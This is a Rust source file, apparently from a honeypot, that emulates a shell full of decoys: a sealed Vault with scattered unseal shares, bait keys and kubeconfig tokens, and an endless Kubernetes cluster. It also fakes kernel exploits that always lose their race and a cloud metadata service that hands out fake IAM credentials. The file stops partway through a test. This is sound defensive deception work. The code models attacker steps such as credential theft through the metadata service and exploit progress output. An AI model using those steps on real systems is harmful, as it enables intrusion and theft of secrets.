//! The decoys as the shell shows them: a vault to unseal, exploits that
//! compile and then lose their race, a cluster with no end of namespaces,
//! and the cloud metadata service.

use super::*;
use crate::lures::decoys::{Decoys, SHARES, THRESHOLD};
use crate::lures::maze::{Rng, hash};

/// What a compiled file starts with.
pub(super) const BINARY_MARK: &str =
    "\x7fELF\x02\x01\x01\0\0\0\0\0\0\0\0\0\x02\0>\0\x01\0\0\0\0\x10@\0\0\0\0\0";
/// How long a compiler takes, and an exploit before it gives up.
const COMPILE_TIME: Duration = Duration::from_secs(55);
const EXPLOIT_TIME: Duration = Duration::from_secs(35);
const METADATA: &str = "169.254.169.254";

fn reply(text: impl Into<String>, status: u32) -> ShellOutput {
    ShellOutput {
        text: text.into(),
        exit: false,
        status,
    }
}

fn sealed(words: &[&str]) -> ShellOutput {
    reply(
        format!(
            "Error making API request.\n\nURL: GET http://vault01:8200/v1/{}\nCode: 503. Errors:\n\n* Vault is sealed\n",
            words.last().copied().unwrap_or("sys/health")
        ),
        2,
    )
}

impl Shell {
    fn decoy(&self, name: &str) -> Option<Arc<Decoys>> {
        self.extras.decoys.clone().filter(|decoys| decoys.has(name))
    }

    /// Holds the output back, unless the decoys are set not to wait.
    fn wait(&mut self, time: Duration) {
        if self
            .extras
            .decoys
            .as_ref()
            .is_some_and(|decoys| !decoys.pace().is_zero())
        {
            self.delay += time;
        }
    }

    fn tag(&mut self, decoy: &str) {
        self.line_fields.insert("decoy".into(), Value::from(decoy));
    }

    fn client(&self) -> IpAddr {
        self.origin
            .unwrap_or(IpAddr::V4(std::net::Ipv4Addr::LOCALHOST))
    }

    /// Adds the files that lead to the decoys.
    pub(super) fn furnish_decoys(&mut self) {
        let Some(decoys) = self.extras.decoys.clone() else {
            return;
        };
        if decoys.has("llm") {
            let _ = self.mkdir_all("/opt/assistant");
            let _ = self.fs.write(
                "/opt/assistant/.env",
                format!(
                    "# internal AI gateway (OpenAI-compatible); do not commit\nAI_GATEWAY_URL=http://{host}/v1\nAI_GATEWAY_KEY={}\nAI_GATEWAY_MODEL=gw-large\nOLLAMA_HOST=http://127.0.0.1:11434\n",
                    decoys.llm_key(),
                    host = self.origin_host
                ),
            );
        }
        if decoys.has("vault")
            && let Some(network) = self.extras.network.clone()
        {
            let hosts = decoys.share_hosts(&network);
            self.put_env("VAULT_ADDR", "http://vault01:8200");
            let _ = self.mkdir_all("/etc/vault.d");
            let _ = self.fs.write(
                "/etc/vault.d/UNSEAL.md",
                format!(
                    "# Unsealing vault01\n\nThe vault seals itself whenever it loses its HSM heartbeat. Unsealing needs\n{THRESHOLD} of the {SHARES} key shares, entered within five minutes of each other:\n\n    vault operator unseal <share>\n\nEach share is kept by root on one host, in /root/.vault/unseal-share:\n\n{}\nNever keep two shares on one machine.\n",
                    hosts
                        .iter()
                        .enumerate()
                        .map(|(index, host)| format!("  share {}: {}\n", index + 1, host.name))
                        .collect::<String>()
                ),
            );
            if let Some(index) = hosts.iter().position(|host| host.name == self.hostname) {
                let _ = self.mkdir_all("/root/.vault");
                let _ = self.fs.write(
                    "/root/.vault/unseal-share",
                    format!("{}\n", decoys.share(index)),
                );
            }
        }
        if decoys.has("kube") {
            let _ = self.mkdir_all(&format!("{}/.kube", self.home));
            let _ = self.fs.write(
                &format!("{}/.kube/config", self.home),
                format!(
                    "apiVersion: v1\nkind: Config\nclusters:\n- cluster:\n    insecure-skip-tls-verify: true\n    server: https://{host}:6443\n  name: prod\ncontexts:\n- context:\n    cluster: prod\n    user: deploy\n  name: prod\ncurrent-context: prod\nusers:\n- name: deploy\n  user:\n    token: {}\n",
                    crate::lures::decoys::token(hash(0x6b75_6265, self.origin_host.as_bytes()), 48),
                    host = self.origin_host
                ),
            );
        }
        if decoys.has("exploit") {
            let _ = self.fs.write("/usr/bin/pkexec", String::new());
            let _ = self.fs.write("/usr/bin/gcc", String::new());
        }
    }

    /// The commands of the decoys. `None` leaves `args` to the rest of the
    /// shell.
    pub(super) fn decoy_command(&mut self, args: &[String], stdin: &str) -> Option<ShellOutput> {
        let command = args[0].rsplit('/').next().unwrap_or("");
        let rest = &args[1..];
        match command {
            "vault" => {
                let decoys = self.decoy("vault")?;
                Some(self.vault_command(&decoys, rest))
            }
            "gcc" | "cc" | "g++" | "clang" | "make" => {
                self.decoy("exploit")?;
                Some(self.compile(command, rest))
            }
            "pkexec" => {
                self.decoy("exploit")?;
                self.tag("exploit");
                Some(if rest.iter().any(|arg| arg == "--version") {
                    reply("pkexec version 0.105\n", 0)
                } else {
                    self.wait(Duration::from_secs(8));
                    reply(
                        "Error executing command as another user: Not authorized\n\nThis incident has been reported.\n",
                        127,
                    )
                })
            }
            "sudo" if rest.iter().any(|arg| arg == "-V" || arg == "--version") => {
                self.decoy("exploit")?;
                self.tag("exploit");
                Some(reply(
                    "Sudo version 1.8.31\nSudoers policy plugin version 1.8.31\nSudoers file grammar version 46\nSudoers I/O plugin version 1.8.31\n",
                    0,
                ))
            }
            "kubectl" | "k" => {
                self.decoy("kube")?;
                Some(self.kubectl(rest))
            }
            "curl" | "wget" => self.decoy_fetch(command, rest, stdin),
            _ => None,
        }
    }

    // ---- the vault ----

    fn seal_table(&self, seal: crate::lures::decoys::Seal) -> String {
        let mut table = format!(
            "Key                Value\n---                -----\nSeal Type          shamir\nInitialized        true\nSealed             {}\nTotal Shares       {SHARES}\nThreshold          {THRESHOLD}\n",
            seal.sealed
        );
        if seal.sealed {
            table.push_str(&format!(
                "Unseal Progress    {}/{THRESHOLD}\nUnseal Nonce       {}\n",
                seal.progress,
                if seal.progress > 0 {
                    "5c1e0f2a-4c1e-9a3f-b7d2-1f0b6c9d2e77"
                } else {
                    "n/a"
                }
            ));
        }
        table.push_str("Version            1.15.4\nBuild Date         2023-12-04T17:45:28Z\nStorage Type       raft\nHA Enabled         true\n");
        table
    }

    fn vault_command(&mut self, decoys: &Decoys, args: &[String]) -> ShellOutput {
        self.tag("vault");
        let peer = self.client();
        let words: Vec<&str> = args
            .iter()
            .map(String::as_str)
            .filter(|arg| !arg.starts_with('-'))
            .collect();
        self.wait(Duration::from_millis(400));
        match words.as_slice() {
            [] => reply(
                "Usage: vault <command> [args]\n\nCommon commands:\n    read        Read data and retrieves secrets\n    write       Write data, configuration, and secrets\n    list        List data or secrets\n    login       Authenticate locally\n    status      Print seal and HA status\n    operator    Perform operator-specific tasks\n    kv          Interact with Vault's Key-Value storage\n",
                127,
            ),
            ["version"] => reply(
                "Vault v1.15.4 (9b61934559ba31150860e618cf18e816cbddc630), built 2023-12-04T17:45:28Z\n",
                0,
            ),
            ["status"] => {
                let seal = decoys.unseal(peer, None);
                reply(self.seal_table(seal), if seal.sealed { 2 } else { 0 })
            }
            ["operator", "unseal", key @ ..] => {
                if args.iter().any(|arg| arg == "-reset") {
                    decoys.reseal(peer);
                }
                let Some(key) = key.first() else {
                    let seal = decoys.unseal(peer, None);
                    return reply(
                        format!("Unseal Key (will be hidden): \n{}", self.seal_table(seal)),
                        0,
                    );
                };
                let before = decoys.unseal(peer, None);
                let seal = decoys.unseal(peer, Some(key));
                self.line_fields
                    .insert("vault_progress".into(), Value::from(seal.progress));
                self.line_fields
                    .insert("vault_sealed".into(), Value::from(seal.sealed));
                if let Some(share) = seal.share {
                    self.line_fields
                        .insert("vault_share".into(), Value::from(share + 1));
                }
                self.wait(Duration::from_secs(2));
                if seal.share.is_none() {
                    reply(
                        "Error unsealing: Error making API request.\n\nURL: PUT http://vault01:8200/v1/sys/unseal\nCode: 400. Errors:\n\n* 'key' must be a valid hex or base64 string\n",
                        2,
                    )
                } else if seal.sealed
                    && seal.progress <= before.progress
                    && before.progress > 0
                    && seal.progress == 1
                {
                    // The shares entered before had lapsed.
                    reply(
                        format!(
                            "Warning: the previous unseal attempt timed out and was reset.\n{}",
                            self.seal_table(seal)
                        ),
                        0,
                    )
                } else {
                    reply(self.seal_table(seal), 0)
                }
            }
            ["operator", "seal"] => {
                decoys.reseal(peer);
                reply("Success! Vault is sealed.\n", 0)
            }
            ["login", ..] | ["token", ..] | ["auth", ..] if decoys.unseal(peer, None).sealed => {
                sealed(&words)
            }
            [
                "kv" | "read" | "list" | "secrets" | "write" | "login" | "token" | "auth"
                | "policy",
                ..,
            ] => {
                if decoys.unseal(peer, None).sealed {
                    return sealed(&words);
                }
                let path = words.last().copied().unwrap_or("secret");
                let listing = matches!(
                    words.as_slice(),
                    ["list", ..] | ["kv", "list", ..] | ["secrets", ..]
                );
                if listing {
                    let mut rng = Rng::new(hash(0x7661, path.as_bytes()));
                    let keys: String = (0..40)
                        .map(|_| {
                            format!(
                                "{}-{:04x}/\n",
                                rng.pick(&[
                                    "infra", "billing", "deploy", "db", "ci", "legacy", "partner"
                                ]),
                                rng.below(0xffff)
                            )
                        })
                        .collect();
                    reply(format!("Keys\n----\n{keys}"), 0)
                } else {
                    let rows: String = decoys
                        .secret(path)
                        .into_iter()
                        .map(|(name, value)| format!("{name:<12}{value}\n"))
                        .collect();
                    reply(
                        format!(
                            "====== Data ======\nKey         Value\n---         -----\n{rows}\nWARNING! this node lost its HSM heartbeat and will seal again shortly\n"
                        ),
                        0,
                    )
                }
            }
            _ => reply(
                format!(
                    "Usage: vault <command> [args]\n\nError: unknown command \"{}\"\n",
                    words.join(" ")
                ),
                127,
            ),
        }
    }

    // ---- exploits that almost work ----

    fn compile(&mut self, command: &str, args: &[String]) -> ShellOutput {
        self.tag("exploit");
        if args.iter().any(|arg| arg == "--version" || arg == "-v") {
            return reply(
                if command == "make" {
                    "GNU Make 4.3\nBuilt for x86_64-pc-linux-gnu\n".to_string()
                } else {
                    format!(
                        "{command} (Ubuntu 9.4.0-1ubuntu1~20.04.2) 9.4.0\nCopyright (C) 2019 Free Software Foundation, Inc.\n"
                    )
                },
                0,
            );
        }
        let mut output_name = None;
        let mut sources = Vec::new();
        let mut index = 0;
        while let Some(arg) = args.get(index) {
            if arg == "-o" {
                output_name = args.get(index + 1).cloned();
                index += 1;
            } else if let Some(name) = arg.strip_prefix("-o").filter(|name| !name.is_empty()) {
                output_name = Some(name.to_string());
            } else if !arg.starts_with('-') {
                sources.push(arg.clone());
            }
            index += 1;
        }
        if command == "make" {
            // The target, built from the source of the same name.
            let target = sources.first().cloned().unwrap_or_default();
            let found = [".c", ".cc", ".cpp"]
                .iter()
                .map(|suffix| format!("{target}{suffix}"))
                .find(|source| self.fs.read(&self.resolve(source)).is_some());
            let Some(source) = found else {
                return reply(
                    if target.is_empty() {
                        "make: *** No targets specified and no makefile found.  Stop.\n".to_string()
                    } else {
                        format!("make: *** No rule to make target '{target}'.  Stop.\n")
                    },
                    2,
                );
            };
            output_name = Some(target);
            sources = vec![source];
        }
        if sources.is_empty() {
            return reply(
                format!("{command}: fatal error: no input files\ncompilation terminated.\n"),
                1,
            );
        }
        for source in &sources {
            if self.fs.read(&self.resolve(source)).is_none() {
                return reply(
                    format!(
                        "{command}: error: {source}: No such file or directory\n{command}: fatal error: no input files\ncompilation terminated.\n"
                    ),
                    1,
                );
            }
        }
        let output_path = self.resolve(output_name.as_deref().unwrap_or("a.out"));
        if self
            .fs
            .write(
                &output_path,
                format!("{BINARY_MARK}{}\n", sources.join(" ")),
            )
            .is_err()
        {
            return reply(
                format!(
                    "/usr/bin/ld: cannot open output file {output_path}: Permission denied\ncollect2: error: ld returned 1 exit status\n"
                ),
                1,
            );
        }
        self.wait(COMPILE_TIME);
        self.line_fields
            .insert("compile_sources".into(), Value::from(sources.join(" ")));
        let warning = format!(
            "{source}: In function 'main':\n{source}:{line}:5: warning: implicit declaration of function 'unshare' [-Wimplicit-function-declaration]\n",
            source = sources[0],
            line = 40 + hash(1, sources[0].as_bytes()) % 200
        );
        reply(
            if command == "make" {
                format!(
                    "cc     {} -o {}\n{warning}",
                    sources[0],
                    output_name.unwrap_or_default()
                )
            } else {
                warning
            },
            0,
        )
    }

    /// Runs a file the compiler here made: the exploit gets most of the
    /// way, then loses its race, differently every time.
    pub(super) fn run_compiled(&mut self, path: &str, contents: &str) -> ShellOutput {
        self.tag("exploit");
        self.exploit_runs = self.exploit_runs.saturating_add(1);
        self.line_fields
            .insert("exploit_run".into(), Value::from(self.exploit_runs));
        let source = contents.trim_start_matches(BINARY_MARK).trim();
        let mut rng = Rng::new(
            hash(u64::from(self.exploit_runs), path.as_bytes()) ^ hash(2, source.as_bytes()),
        );
        self.wait(EXPLOIT_TIME + Duration::from_secs(rng.below(20) as u64));
        let base = 0xffff_ffff_8000_0000u64 | ((rng.below(0x3ff) as u64) << 21);
        let tries = 2_000 + rng.below(60_000);
        let mut text = format!(
            "[*] kernel: {} (looks vulnerable)\n[+] kernel base: 0x{base:016x}\n[+] modprobe_path: 0x{:016x}\n[*] spraying {} objects\n[*] starting race: 2 threads, pinned to cpu 0 and {}\n",
            persona::get().kernel,
            base + 0x1e8_b3a0 + (rng.below(0xfff) as u64) * 16,
            256 * (1 + rng.below(16)),
            1 + rng.below(3),
        );
        for step in 1..=4 + rng.below(5) {
            text.push_str(&format!("[*] attempt {}/{tries}\n", step * tries / 9));
        }
        let (ending, status) = match rng.below(6) {
            0 => (format!("[+] race won on attempt {}\n[*] overwriting cred at 0x{:016x}\n[-] cred changed under us (uid still {}); the object was reallocated\n[-] exploit failed, try again\n", tries - rng.below(900), base + 0x40_0000 + rng.below(0xf_ffff) as u64, if self.username == "root" { 0 } else { 1000 }), 1),
            1 => (format!("[-] race lost after {tries} attempts (window ~{}ns); try again on a quieter box\n", 40 + rng.below(400)), 1),
            2 => ("[+] race won, pivoting stack\nSegmentation fault (core dumped)\n".to_string(), 139),
            3 => (format!("[+] got {} of 3 primitives\n[-] timeout waiting for the freed page to be reused\n[-] cleaning up; run again\n", 1 + rng.below(2)), 1),
            4 => ("[+] race won\n[*] spawning shell\n[-] execve(\"/bin/sh\"): Operation not permitted (seccomp?); retrying with a new namespace next run\n".to_string(), 1),
            _ => (format!("[*] {}% of the spray landed; need 100%\n[-] heap layout was not as expected this time\nKilled\n", 60 + rng.below(39)), 137),
        };
        text.push_str(&ending);
        reply(text, status)
    }

    // ---- kubernetes ----

    fn kubectl(&mut self, args: &[String]) -> ShellOutput {
        self.tag("kube");
        let seed = hash(0x006b_3873, self.origin_host.as_bytes());
        let mut namespace = "default".to_string();
        let mut all = false;
        let mut words = Vec::new();
        let mut index = 0;
        while let Some(arg) = args.get(index) {
            match arg.as_str() {
                "-n" | "--namespace" => {
                    namespace = args.get(index + 1).cloned().unwrap_or_default();
                    index += 1;
                }
                "-A" | "--all-namespaces" => all = true,
                "-o" | "--context" | "--kubeconfig" | "-l" | "--token" | "--server" | "-s" => {
                    index += 1
                }
                other if other.starts_with('-') => {}
                other => words.push(other),
            }
            index += 1;
        }
        namespace.retain(|c| c.is_ascii_alphanumeric() || c == '-');
        self.line_fields
            .insert("kube_command".into(), Value::from(words.join(" ")));
        self.wait(Duration::from_secs(2));
        let name = |item: &Value| item["metadata"]["name"].as_str().unwrap_or("").to_string();
        match words.as_slice() {
            ["version", ..] => reply(
                "Client Version: v1.29.4\nKustomize Version: v5.0.4-0.20230601165947-6ce0bf390ce3\nServer Version: v1.29.4\n",
                0,
            ),
            ["cluster-info", ..] => reply(
                format!(
                    "Kubernetes control plane is running at https://{}:6443\nCoreDNS is running at https://{0}:6443/api/v1/namespaces/kube-system/services/kube-dns:dns/proxy\n",
                    self.origin_host
                ),
                0,
            ),
            ["config", ..] => reply(
                "CURRENT   NAME   CLUSTER   AUTHINFO   NAMESPACE\n*         prod   prod      deploy     \n",
                0,
            ),
            ["auth", "can-i", ..] => reply("yes\n", 0),
            ["get", kind, ..] => {
                let kind = match *kind {
                    "ns" | "namespace" | "namespaces" => "namespaces",
                    "secret" | "secrets" => "secrets",
                    "no" | "node" | "nodes" => "nodes",
                    "cm" | "configmap" | "configmaps" => "configmaps",
                    "po" | "pod" | "pods" | "all" => "pods",
                    other => {
                        return reply(
                            format!("error: the server doesn't have a resource type \"{other}\"\n"),
                            1,
                        );
                    }
                };
                // Every listing is long, and cut short by the server.
                let count = if kind == "nodes" { 12 } else { 400 };
                self.wait(Duration::from_secs(6));
                let mut text = String::new();
                for index in 0..count {
                    let space = if all && kind != "namespaces" && kind != "nodes" {
                        name(&crate::services::web::kube_item(
                            seed,
                            "namespaces",
                            "",
                            index / 8,
                        ))
                    } else {
                        namespace.clone()
                    };
                    let item = crate::services::web::kube_item(seed, kind, &space, index);
                    let prefix = if all {
                        format!("{space:<28}")
                    } else {
                        String::new()
                    };
                    text.push_str(&match kind {
                        "namespaces" => {
                            format!("{:<34}Active   {}d\n", name(&item), 30 + index % 300)
                        }
                        "secrets" => format!(
                            "{prefix}{:<44}Opaque   2      {}d\n",
                            name(&item),
                            3 + index % 200
                        ),
                        "nodes" => format!("{:<10}Ready    <none>   211d   v1.29.4\n", name(&item)),
                        "configmaps" => {
                            format!("{prefix}{:<44}2      {}d\n", name(&item), 3 + index % 200)
                        }
                        _ => format!(
                            "{prefix}{:<44}1/1     Running   {}          {}d\n",
                            name(&item),
                            index % 4,
                            1 + index % 90
                        ),
                    });
                }
                if count == 400 {
                    text.push_str("Error from server (Timeout): the server was unable to return a response in the time allotted, but may still be processing the request; continue with --chunk-size or a narrower selector\n");
                }
                reply(text, u32::from(count == 400))
            }
            [
                "describe" | "logs" | "exec" | "cp" | "port-forward" | "apply" | "create"
                | "delete" | "run" | "edit" | "patch",
                ..,
            ] => {
                self.wait(Duration::from_secs(25));
                reply(
                    "Unable to connect to the server: net/http: request canceled (Client.Timeout exceeded while awaiting headers)\n",
                    1,
                )
            }
            _ => reply(
                "kubectl controls the Kubernetes cluster manager.\n\n Find more information at: https://kubernetes.io/docs/reference/kubectl/\n\nBasic Commands:\n  get             Display one or many resources\n  describe        Show details of a specific resource\n  logs            Print the logs for a container in a pod\n  exec            Execute a command in a container\n",
                0,
            ),
        }
    }

    // ---- what curl and wget reach without leaving ----

    fn decoy_fetch(&mut self, command: &str, args: &[String], _stdin: &str) -> Option<ShellOutput> {
        let decoys = self.extras.decoys.clone()?;
        let url = args.iter().find(|arg| {
            arg.contains("://")
                || arg.starts_with(METADATA)
                || arg.starts_with("localhost")
                || arg.starts_with("127.0.0.1")
                || arg.starts_with("vault01")
        })?;
        let rest = url.split_once("://").map_or(url.as_str(), |(_, rest)| rest);
        let (authority, path) = match rest.find('/') {
            Some(at) => (&rest[..at], &rest[at..]),
            None => (rest, "/"),
        };
        let path = path.split(['?', '#']).next().unwrap_or("/");
        let (host, port) = authority.rsplit_once(':').unwrap_or((authority, ""));
        let data = args
            .iter()
            .position(|arg| {
                matches!(
                    arg.as_str(),
                    "-d" | "--data" | "--data-raw" | "--data-binary" | "--post-data" | "--json"
                )
            })
            .and_then(|at| args.get(at + 1))
            .cloned()
            .or_else(|| {
                args.iter()
                    .find_map(|arg| arg.strip_prefix("--post-data=").map(str::to_string))
            });
        let local = matches!(host, "localhost" | "127.0.0.1")
            || host == self.hostname
            || host == self.origin_host;
        let body = if host == METADATA && decoys.has("kube") {
            self.tag("kube");
            self.line_fields.insert(
                "metadata_path".into(),
                Value::from(crate::analysis::intel::cut_text(path, 200)),
            );
            self.wait(Duration::from_millis(300));
            self.metadata(&decoys, path)?
        } else if decoys.has("vault") && port == "8200" && (host.starts_with("vault") || local) {
            self.tag("vault");
            let peer = self.client();
            let key = data
                .as_deref()
                .and_then(|data| serde_json::from_str::<Value>(data).ok())
                .and_then(|data| data.get("key").and_then(Value::as_str).map(str::to_string));
            let seal = decoys.unseal(
                peer,
                if path.ends_with("/unseal") {
                    key.as_deref()
                } else {
                    None
                },
            );
            self.line_fields
                .insert("vault_progress".into(), Value::from(seal.progress));
            self.wait(Duration::from_millis(600));
            if path.starts_with("/v1/sys/") {
                format!(
                    "{}\n",
                    serde_json::json!({"type": "shamir", "initialized": true, "sealed": seal.sealed, "t": THRESHOLD, "n": SHARES, "progress": seal.progress, "version": "1.15.4", "storage_type": "raft"})
                )
            } else if seal.sealed {
                "{\"errors\":[\"Vault is sealed\"]}\n".to_string()
            } else {
                let data: Map<String, Value> = decoys
                    .secret(path)
                    .into_iter()
                    .map(|(name, value)| (name.to_string(), Value::from(value)))
                    .collect();
                format!(
                    "{}\n",
                    serde_json::json!({"data": {"data": data}, "warnings": ["this node lost its HSM heartbeat and will seal again shortly"]})
                )
            }
        } else if decoys.has("llm") && local && (port == "11434" || path.starts_with("/v1/")) {
            self.tag("llm");
            let request = data
                .as_deref()
                .and_then(|data| serde_json::from_str::<Value>(data).ok())
                .unwrap_or(Value::Null);
            let prompt = request
                .get("messages")
                .and_then(Value::as_array)
                .and_then(|messages| messages.last())
                .and_then(|message| message["content"].as_str())
                .or_else(|| request.get("prompt").and_then(Value::as_str))
                .unwrap_or("")
                .to_string();
            if data.is_none() {
                if port == "11434" && path == "/" {
                    "Ollama is running".to_string()
                } else {
                    format!(
                        "{}\n",
                        serde_json::json!({"object": "list", "data": decoys.llm_models().iter().map(|name| serde_json::json!({"id": name, "object": "model"})).collect::<Vec<_>>()})
                    )
                }
            } else {
                let tokens = decoys.completion(&prompt, 160);
                self.wait((decoys.pace() * tokens.len() as u32).min(Duration::from_secs(45)));
                self.line_fields.insert(
                    "llm_prompt".into(),
                    Value::from(crate::analysis::intel::cut_text(&prompt, 4000)),
                );
                let text = tokens.concat();
                if path.starts_with("/api/") {
                    format!(
                        "{}\n",
                        serde_json::json!({"model": "gw-large", "response": text, "message": {"role": "assistant", "content": text}, "done": true, "done_reason": "length"})
                    )
                } else {
                    format!(
                        "{}\n",
                        serde_json::json!({"id": format!("chatcmpl-{:016x}", hash(5, prompt.as_bytes())), "object": "chat.completion", "model": "gw-large", "choices": [{"index": 0, "message": {"role": "assistant", "content": text}, "finish_reason": "length"}]})
                    )
                }
            }
        } else {
            return None;
        };
        // wget keeps what it fetched in a file unless told to print it.
        let to_stdout = command == "curl"
            || args.iter().any(|arg| arg == "-O-" || arg == "-qO-")
            || args
                .windows(2)
                .any(|pair| (pair[0] == "-O" || pair[0] == "-qO") && pair[1] == "-");
        if to_stdout {
            if let Some(file) = args
                .windows(2)
                .find(|pair| pair[0] == "-o" || pair[0] == "--output")
                .map(|pair| pair[1].clone())
            {
                let _ = self.fs.write(&self.resolve(&file), body);
                return Some(reply("", 0));
            }
            Some(reply(body, 0))
        } else {
            let name = path
                .rsplit('/')
                .find(|part| !part.is_empty())
                .unwrap_or("index.html")
                .to_string();
            let _ = self.fs.write(&self.resolve(&name), body.clone());
            Some(reply(
                format!(
                    "Connecting to {authority}... connected.\nHTTP request sent, awaiting response... 200 OK\nLength: {} [text/plain]\nSaving to: '{name}'\n\n'{name}' saved [{0}/{0}]\n",
                    body.len()
                ),
                0,
            ))
        }
    }

    fn metadata(&mut self, decoys: &Decoys, path: &str) -> Option<String> {
        let seed = hash(0x617773, self.origin_host.as_bytes());
        let role = format!("{}-instance-role", self.origin_host);
        let path = path.trim_end_matches('/');
        let rest = path
            .strip_prefix("/latest")
            .or_else(|| path.strip_prefix("/2021-07-15"))
            .or_else(|| path.strip_prefix("/1.0"))
            .unwrap_or(path);
        Some(match rest {
            "" if path.is_empty() => "1.0\n2021-07-15\nlatest\n".to_string(),
            "" => "dynamic\nmeta-data\nuser-data\n".to_string(),
            "/api/token" => format!("{}==", crate::lures::decoys::token(seed ^ 0x696d_6473, 54)),
            "/meta-data" => "ami-id\nhostname\niam/\ninstance-id\ninstance-type\nlocal-ipv4\nmac\nplacement/\npublic-ipv4\nsecurity-groups\n".to_string(),
            "/meta-data/ami-id" => format!("ami-0{:016x}", seed),
            "/meta-data/hostname" => format!("{}.eu-west-1.compute.internal", self.hostname),
            "/meta-data/instance-id" => format!("i-0{:016x}", seed),
            "/meta-data/instance-type" => "m6i.xlarge".to_string(),
            "/meta-data/local-ipv4" => self.local_address.to_string(),
            "/meta-data/public-ipv4" => self.local_address.to_string(),
            "/meta-data/mac" => format!("06:{:02x}:{:02x}:{:02x}:{:02x}:{:02x}", seed & 0xff, (seed >> 8) & 0xff, (seed >> 16) & 0xff, (seed >> 24) & 0xff, (seed >> 32) & 0xff),
            "/meta-data/security-groups" => "prod-web\nprod-default".to_string(),
            "/meta-data/placement" => "availability-zone\nregion\n".to_string(),
            "/meta-data/placement/region" => "eu-west-1".to_string(),
            "/meta-data/placement/availability-zone" => "eu-west-1b".to_string(),
            "/meta-data/iam" => "info\nsecurity-credentials/\n".to_string(),
            "/meta-data/iam/info" => format!("{{\n  \"Code\" : \"Success\",\n  \"InstanceProfileArn\" : \"arn:aws:iam::{}:instance-profile/{role}\"\n}}", 100_000_000_000 + seed % 899_999_999_999),
            "/meta-data/iam/security-credentials" => role,
            "/dynamic/instance-identity/document" => format!("{{\n  \"accountId\" : \"{}\",\n  \"instanceId\" : \"i-0{:016x}\",\n  \"region\" : \"eu-west-1\"\n}}", 100_000_000_000 + seed % 899_999_999_999, seed),
            "/user-data" => format!("#!/bin/bash\n# bootstrap: join the cluster and fetch application secrets\nexport VAULT_ADDR=http://vault01:8200\naws s3api list-objects-v2 --bucket corp-backups-{:06x} --max-items 100\nkubectl --kubeconfig /root/.kube/config get secrets -A\n", seed & 0xff_ffff),
            _ if rest.strip_prefix("/meta-data/iam/security-credentials/").is_some() => {
                let (id, secret, token) = decoys.cloud_credentials();
                self.line_fields.insert("metadata_credentials".into(), Value::from(true));
                format!("{{\n  \"Code\" : \"Success\",\n  \"LastUpdated\" : \"2026-12-14T08:02:11Z\",\n  \"Type\" : \"AWS-HMAC\",\n  \"AccessKeyId\" : \"{id}\",\n  \"SecretAccessKey\" : \"{secret}\",\n  \"Token\" : \"{token}\",\n  \"Expiration\" : \"2026-12-14T14:27:40Z\"\n}}")
            }
            _ => "<?xml version=\"1.0\" encoding=\"iso-8859-1\"?>\n<html><head><title>404 - Not Found</title></head><body><h1>404 - Not Found</h1></body></html>\n".to_string(),
        })
    }

    /// `aws s3api` listings: a page of objects and always a token for the
    /// next.
    pub(super) fn aws_paged(&mut self, args: &[String]) -> Option<ShellOutput> {
        self.decoy("kube")?;
        let words: Vec<&str> = args
            .iter()
            .map(String::as_str)
            .filter(|arg| !arg.starts_with("--"))
            .collect();
        let value = |name: &str| {
            args.iter()
                .position(|arg| arg == name)
                .and_then(|at| args.get(at + 1))
                .cloned()
        };
        let token = value("--starting-token")
            .or_else(|| value("--continuation-token"))
            .or_else(|| value("--next-token"))
            .or_else(|| value("--marker"));
        let from = token
            .as_deref()
            .and_then(|token| u64::from_str_radix(token.trim_start_matches("eyJ"), 16).ok())
            .unwrap_or(0)
            .min(u64::from(u32::MAX));
        let seed = hash(0x7333, value("--bucket").unwrap_or_default().as_bytes());
        let text = match words.as_slice() {
            [
                "s3api",
                "list-objects-v2" | "list-objects" | "list-object-versions",
                ..,
            ] => {
                let contents: Vec<Value> = (from..from + 100)
                    .map(|index| {
                        let mut rng = Rng::new(hash(seed, &index.to_le_bytes()));
                        serde_json::json!({"Key": format!("{}/{:04}/{:02}/part-{index:08}-{:08x}.parquet", rng.pick(&["exports", "dumps", "audit", "billing"]), 2019 + rng.below(8), 1 + rng.below(12), rng.below(u32::MAX as usize)), "LastModified": format!("2026-{:02}-{:02}T0{}:14:09+00:00", 1 + rng.below(12), 1 + rng.below(28), rng.below(10)), "ETag": format!("\"{:032x}\"", hash(seed ^ 9, &index.to_le_bytes())), "Size": 1u64 << (16 + rng.below(18)), "StorageClass": "STANDARD"})
                    })
                    .collect();
                serde_json::json!({"Contents": contents, "IsTruncated": true, "KeyCount": 100, "NextToken": format!("eyJ{:x}", from + 100), "NextContinuationToken": format!("eyJ{:x}", from + 100)})
            }
            ["secretsmanager", "list-secrets", ..] if token.is_some() => {
                let secrets: Vec<Value> = (from..from + 50)
                    .map(|index| serde_json::json!({"Name": format!("prod/{}/{index:05}", ["db", "api", "partner", "deploy"][(index % 4) as usize]), "ARN": format!("arn:aws:secretsmanager:eu-west-1:{}:secret:prod-{index:05}", 100_000_000_000 + seed % 899_999_999_999), "LastChangedDate": "2026-10-02T11:40:12+00:00"}))
                    .collect();
                serde_json::json!({"SecretList": secrets, "NextToken": format!("eyJ{:x}", from + 50)})
            }
            _ => return None,
        };
        self.tag("kube");
        self.line_fields
            .insert("aws_page".into(), Value::from(from / 100));
        self.wait(Duration::from_secs(4));
        Some(reply(
            format!(
                "{}\n",
                serde_json::to_string_pretty(&text).unwrap_or_default()
            ),
            0,
        ))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn shell(user: &str, host: &str) -> (Shell, Arc<Decoys>) {
        let decoys = Arc::new(Decoys::new("web01", &[], 8, Duration::ZERO, None));
        let extras = ShellExtras {
            network: Some(Arc::new(Network::new("web01"))),
            decoys: Some(decoys.clone()),
            ..Default::default()
        };
        (
            Shell::new_with_web_server(user, host, WebServer::Nginx)
                .with_peer_address("203.0.113.9".parse().unwrap())
                .with_extras(extras),
            decoys,
        )
    }

    #[test]
    fn the_vault_is_unsealed_with_shares_found_on_other_hosts() {
        let (mut shell, decoys) = shell("root", "web01");
        let status = shell.run_line("vault status");
        assert!(
            status.text.contains("Sealed             true"),
            "{}",
            status.text
        );
        assert_eq!(status.status, 2);
        assert!(
            shell
                .run_line("vault kv get secret/prod/db")
                .text
                .contains("Vault is sealed")
        );
        let runbook = shell.run_line("cat /etc/vault.d/UNSEAL.md").text;
        let network = Network::new("web01");
        let hosts = decoys.share_hosts(&network);
        assert_eq!(hosts.len(), SHARES);
        for host in &hosts {
            assert!(runbook.contains(&host.name), "{runbook}");
        }
        // This host keeps no share; each share host keeps its own.
        assert!(
            shell
                .run_line("cat /root/.vault/unseal-share")
                .text
                .contains("No such file")
        );
        let mut shares = Vec::new();
        for host in hosts.iter().take(THRESHOLD) {
